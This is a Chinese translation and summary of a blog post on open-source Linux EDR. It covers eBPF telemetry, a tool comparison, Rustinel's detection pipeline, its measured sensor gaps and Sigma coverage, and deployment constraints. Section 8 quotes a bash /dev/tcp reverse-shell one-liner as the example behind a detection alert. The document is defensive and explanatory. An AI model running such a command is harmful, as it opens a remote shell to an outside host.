# Linux 开源 EDR：工具、遥测与检测 — 翻译与总结

> 原文：[Open-Source EDR for Linux: Tools, Telemetry, and Detection](https://rustinel.io/blog/open-source-edr-for-linux/)
> 原文更新：2026 年 10 月
> 翻译与总结：2026-11-13
> 归类：`edr` / 平台遥测
> 说明：这是 Linux 缺口写得最具体的一篇。和规则库关于 fexit/`accept` 的说法冲突，索引里已标出。

## 一、这篇在说什么

「Linux EDR」这个词被用得很松。作者给的最低标准是三件事：采集内核级遥测（进程、网络、文件），对遥测评估检测逻辑，产出可处置的告警。只采集并转发日志的更接近 Agent。在数据离开主机之前就在本地评估规则的，更接近商业 EDR 在端点上做的那一半。

Rustinel 在 Linux 上用 eBPF 采集进程、网络、文件和 DNS，在本地评估 Sigma、YARA 和 IOC，输出 ECS NDJSON，不要求云后端或专有格式。

## 二、为什么 Linux 比 Windows 难

Windows 有 ETW 这一条统一的遥测总线。Linux 没有对应物，防御方历史上把 auditd、syslog、内核模块、netfilter，以及后来的 eBPF 拼在一起。

影响选型的差异：

- **没有单一遥测总线。** 系统调用来自 auditd，网络来自 netfilter/tc，进程事件来自 proc，各走各的。
- **内核版本跨度大。** 企业环境从 4.x 到 6.x。eBPF 特性差异很大，依赖新特性的传感器可能在旧内核上加载失败。
- **容器和 Kubernetes。** 命名空间和重叠的 PID 让进程与网络归因变复杂。eBPF 跑在宿主机内核里，不必改容器镜像就能看到容器里的活动。
- **发行版差异。** Ubuntu、RHEL、Debian、Alpine 的默认内核配置、安全模块（SELinux 或 AppArmor）和日志设施不同。

## 三、Linux EDR 的遥测类别

不论用哪套工具，作者认为有效检测依赖这些类别：

| 类别 | 为什么重要 |
|------|------------|
| 进程执行 | 每次 `execve` 的命令行、PID、父 PID、用户。作者认为这是检测攻击行为最有价值的单一来源 |
| 网络连接 | 出入站 TCP/UDP 加上进程归因。C2、横向移动、外传 |
| 文件活动 | `/etc`、`/tmp`、`/var`、cron、SSH authorized_keys 上的创建、修改、删除 |
| DNS | 便于对威胁情报。能看见什么取决于钩子位置 |
| 用户与提权 | `sudo`、`su`、SUID 执行、`setuid` / `setgid` |
| 内核模块 | `insmod`、`rmmod`、模块加载。rootkit |
| 计划任务 | crontab、systemd timer、`/etc/cron.*` |

这是「一类检测应该有什么」的清单，不是 Rustinel 已经全部挂钩的清单。下面的缺口要一起读。

## 四、作者眼中的 eBPF

eBPF 程序在内核里跑，不改内核源码，也不加载传统内核模块。验证器拒绝则不加载。对端点检测，它意味着可以挂上系统调用和内核函数，开销低，也不把内核稳定性押在外部模块上。

作者列出的能力是一般性的：钩 `execve`、钩套接字、钩 `open` / `write` / `unlink`、不改镜像就能看容器、运行时加载卸载。Rustinel 实际挂了哪些，以第六节为准，不要把这段能力列表当成它的钩子表。

## 五、开源工具对照

| 工具 | 遥测 | 检测 | 告警格式 |
|------|------|------|----------|
| Rustinel | Linux eBPF，Windows ETW | Sigma + YARA + IOC，在端点本地评估 | ECS NDJSON |
| Falco | eBPF / 内核模块 | 自己的规则语言，在传感器侧评估 | JSON / syslog |
| Tetragon | Cilium eBPF | TracingPolicy CRD，Kubernetes 原生的策略执行 | JSON / gRPC |
| Wazuh | auditd、syslog、文件完整性 | 规则在 manager 上评估 | Wazuh alerts JSON |
| osquery | 可用 SQL 查询的 OS 状态 | 定时查询 + FIM；没有本地实时检测引擎 | JSON 日志 |
| auditd | Linux audit 子系统 | 按系统调用属性写规则；通常转发到 SIEM 再检测 | audit 日志 / syslog |

作者认为最重要的分界是**检测发生在哪**。auditd 和 osquery 主要是采集器，规则在 SIEM。Rustinel 和 Falco 在端点评估，SIEM 转发断了告警仍能产生，规则是可携带的文件，不是 SIEM 私有查询语言。

这张表是定位，不是性能或检出率对照。页面没有给出和 Falco / Tetragon 的开销或覆盖率实验。

## 六、Rustinel 的 Linux 管道

```mermaid
flowchart TD
  K["eBPF 程序挂在内核函数上<br/>进程 / 网络 / 文件"] --> RB["BPF ring buffer"]
  RB --> US["用户态 Agent"]
  US --> NORM["归一成跨平台、ECS 对齐的模型"]
  NORM --> S["Sigma"]
  NORM --> Y["YARA：进程启动的可执行文件、合格落盘文件<br/>内存扫描打开时还包括进程内存"]
  NORM --> I["IOC：哈希、IP/CIDR、域名、路径正则"]
  S --> A["ECS NDJSON"]
  Y --> A
  I --> A
```

同一套 Sigma 和 YARA 也可以对 Windows ETW 和 macOS Endpoint Security 事件评估，因为先归一化。作者紧接着写：原则上的可移植不是实践中的可移植。规则只在 logsource 被采集、引用字段都有值时才开火。

## 七、这篇写明的 Linux 传感器缺口

这些被说成是方法的性质，不只是某一版实现的临时缺陷。测量口径是 2026 年 8 月。

| 缺口 | 具体说法 |
|------|----------|
| 网络只有出站 `connect()` | 没有入站，也没有 `accept()`。每条事件都是 `Initiated: true`。选 `Initiated: 'false'` 的规则没有东西可匹配。入站是缺失，不是误报 |
| 源 IP 和源端口缺失 | 不是填 0。系统调用不携带它们。事后从 `/proc/net` 重建有对错套接字的风险，并且在连接抖动时会拖住 ring 的排空。作者选择什么都不报，而不是报 `0.0.0.0` |
| DNS 只有 UDP 53 | DNS-over-TCP、DoH、DoT 不可见。不解析应答。除 A、NS、CNAME、PTR、TXT、AAAA 以外的类型记成字面量 `OTHER` |
| 路径从末尾截断 | 突发时映像路径退回 255 字节的原始 `execve` 参数。文件路径上限 511 字节。截掉的是路径**末尾**，所以 `endswith` 和扩展名指标正好失效。事件会标记截断，规则仍然漏 |
| `User` 是 real UID | 不是 effective UID。setuid 二进制使进程以 root 身份运行时，报的是非特权调用者。测量：用户态 `euid=0`，传感器 `User=1000`。Sigma 的 `User` 指进程正在使用的身份，即 effective UID，所以这是语义错配 |
| 没有库加载、模块加载、ptrace | 这些类别的 Sigma 规则不会匹配。作者说听起来很严重，但公开语料里这些类别解锁的规则数是 0 |

8 月测量：**248 条 SigmaHQ Linux 规则里 177 条（71.4%）能开火**。剩下 65 条里有 **54 条是 auditd 规则**，用的是原始 auditd 字段，不是「再多挂几个 eBPF 钩子」能补上的。作者的结论是：直觉上 Linux 传感器下一步该做的那些特性，对这份语料的解锁数是零。

规则库里的「内核模块从可疑路径加载」看的是 `insmod` / `modprobe` 的命令行，不是模块加载事件。这和「没有 module-load 事件」不矛盾，也不推翻「公开语料里模块加载类规则解锁数为 0」——那说的是 SigmaHQ，不是他们自己的 120 条。

和规则库的冲突：规则正文写 rustinel 1.6.0 起 fexit 层会上报 accepted connection。这篇 2026-10 的文本仍写没有 `accept()`。未核对源码之前，不能把入站可见性当成已实现能力，也不能把这篇的否定当成 v1.9.1 的最终行为。

## 八、反弹 shell 告警示例

场景是 `python3` 拉起：

```text
bash -i >& /dev/tcp/203.0.113.42/4444 0>&1
```

告警要点：`event.provider: ebpf`，`event.code: 1`，`event.action: process-start`，`rule.engine: Sigma`，`process.parent.name: python3`，`user.name: www-data`，`edr.process.image_source: proc`。父进程名被写进告警，用来看利用链。

`/dev/tcp` 是 bash / ksh93 的伪设备，不是内核设备。这条检测依赖命令行遥测，不依赖看见那条 TCP 连接本身。规则库把这一点写得更清楚。

## 九、部署约束

- **内核与 BTF。** Linux 5.8+ **并且要有 BTF**。没有 BTF 的内核不论版本都不支持。不少受限容器环境也不支持。上线前要在机群上同时检查版本和 BTF。
- **能力。** 加载 eBPF 需要 `CAP_BPF` + `CAP_PERFMON` + `CAP_NET_ADMIN`，或者 `CAP_SYS_ADMIN`。生产上意味着作为原生 systemd 服务跑。
- **跑在宿主机上，不要跑在容器里。** 宿主机内核里的 eBPF 程序会自动看到全部容器工作负载。
- **过载丢事件。** 通道有界，丢事件而不是堵住内核生产者。突发时得到的是检测缺口，不是变慢，丢掉的不会重放。丢失按通道计数，`rustinel doctor` 能看到。应当对丢失告警，而不是把安静的主机当成没有事发生。
- **规则从高置信集合开始。** 嘈杂服务器上铺开大规则集会很快产生告警疲劳。

## 十、一句话

Linux 上的 Rustinel 是一个要求 5.8+BTF 的 eBPF 传感器，本地跑 Sigma/YARA/IOC。2026-10 这篇把网络收成出站 `connect()`，把 `User` 收成 real UID，把路径截断对 `endswith` 的破坏写明了。公开 Sigma 语料里它打不开的，主要是 auditd 字段模型，不是少挂了几个钩子。
